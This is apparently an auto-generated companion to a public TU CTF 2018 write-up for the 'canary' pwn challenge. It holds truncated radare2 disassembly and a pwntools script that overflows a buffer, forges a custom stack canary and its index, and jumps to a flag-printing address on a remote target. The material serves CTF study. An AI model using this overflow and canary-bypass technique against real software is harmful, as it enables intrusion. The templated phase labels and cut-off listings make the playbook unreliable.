# canary

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0C371B76F1C103F`
> Repository: ByteBandits/writeups
> Original path: tu-ctf-2018/pwn/canary/jaiverma/README.md
> Source: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/canary/jaiverma/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Tu CTF 2018
**Difficulty:** 

## Description

Public tu ctf 2018 write-up for canary.

## Concept

Reproduce the documented solution for canary and recover the flag.

## Objective

Reproduce the documented solution for canary and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, pwntools, gdb, radare2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** [0x0804860b]> pdf @sym.initCanary
┌ (fcn) sym.initCanary 87
│   sym.initCanary (void *s);
│           ; arg void *s @ ebp+0x8
│           ; CALL XREF from sym.doCanary (0x80486e9)
│           0x0804860b      55             push ebp
│           0x0804860c      89e5           mov ebp, esp
│           0x0804860e      6a28           push 0x28                   ; '(' ; 40 ; size_t n
│           0x08048610      6a00           push 0                      ; int c
│           0x08048612      ff7508         push dword [s]              ; void *s
│           0x08048615      e8d6feffff     call sym.imp.memset         ; void *memset(void *s, int c, size_t n)
│           0x0804861a      83c40c         add esp, 0xc
│           0x0804861d      8b4508         mov eax, dword [s]          ; [0x8:4]=-1 ; 8
│           0x08048620      8d5028         lea edx, [eax + 0x28]       ; '(' ; 40
│           0x08048623      a140a00408     mov eax, dword obj.devrand  ; [0x804a040:4]=-1
│           0x08048628      6a04           push 4                      ; 4 ; size_t nbyte
│           0x0804862a      52             push edx                    ; void *buf
│           0x0804862b      50             push eax

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** [...buffer...][canary][index]

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** [0x0804860b]> pdf @sym.checkCanary
┌ (fcn) sym.checkCanary 62
│   sym.checkCanary (void *arg_8h);
│           ; var unsigned int local_8h @ ebp-0x8
│           ; var int local_4h @ ebp-0x4
│           ; arg void *arg_8h @ ebp+0x8
│           ; CALL XREF from sym.doCanary (0x8048707)
│           0x08048662      55             push ebp
│           0x08048663      89e5           mov ebp, esp
│           0x08048665      83ec08         sub esp, 8
│           0x08048668      8b4508         mov eax, dword [arg_8h]     ; [0x8:4]=-1 ; 8
│           0x0804866b      8b4028         mov eax, dword [eax + 0x28] ; [0x28:4]=-1 ; '(' ; 40
│           0x0804866e      8945fc         mov dword [local_4h], eax
│           0x08048671      8b4508         mov eax, dword [arg_8h]     ; [0x8:4]=-1 ; 8
│           0x08048674      8b402c         mov eax, dword [eax + 0x2c] ; [0x2c:4]=-1 ; ',' ; 44
│           0x08048677      8b0485a0a004.  mov eax, dword [eax*4 + obj.cans] ; [0x804a0a0:4]=0
│           0x0804867e      8945f8         mov dword [local_8h], eax
│           0x08048681      8b45fc         mov eax, dword [local_4h]
│           0x08048684      3b45f8         cmp eax, dword [local_8h]
│       ┌─< 0x0

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```python
from pwn import *

context(arch='i386', os='linux')
# p = process('./canary')
p = remote('{target_ip}', 12345)

pass_addr = 0x080486b7

payload = ''
payload += 'a' * 0x28
payload += p32(0x0)
payload += p32(0x1)
payload += 'a' * 8
payload += p32(pass_addr)

p.sendline(payload)
p.recvuntil("c'mon in\n")
flag = p.recvuntil('\n').strip()
log.success(flag)
```

## Source

- Repository: `ByteBandits/writeups`
- Path: `tu-ctf-2018/pwn/canary/jaiverma/README.md`
- Commit: `dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778`
- URL: https://github.com/ByteBandits/writeups/blob/dbf943fea5da5ec3b2d7d6048b8ab1bdb2be8778/tu-ctf-2018/pwn/canary/jaiverma/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
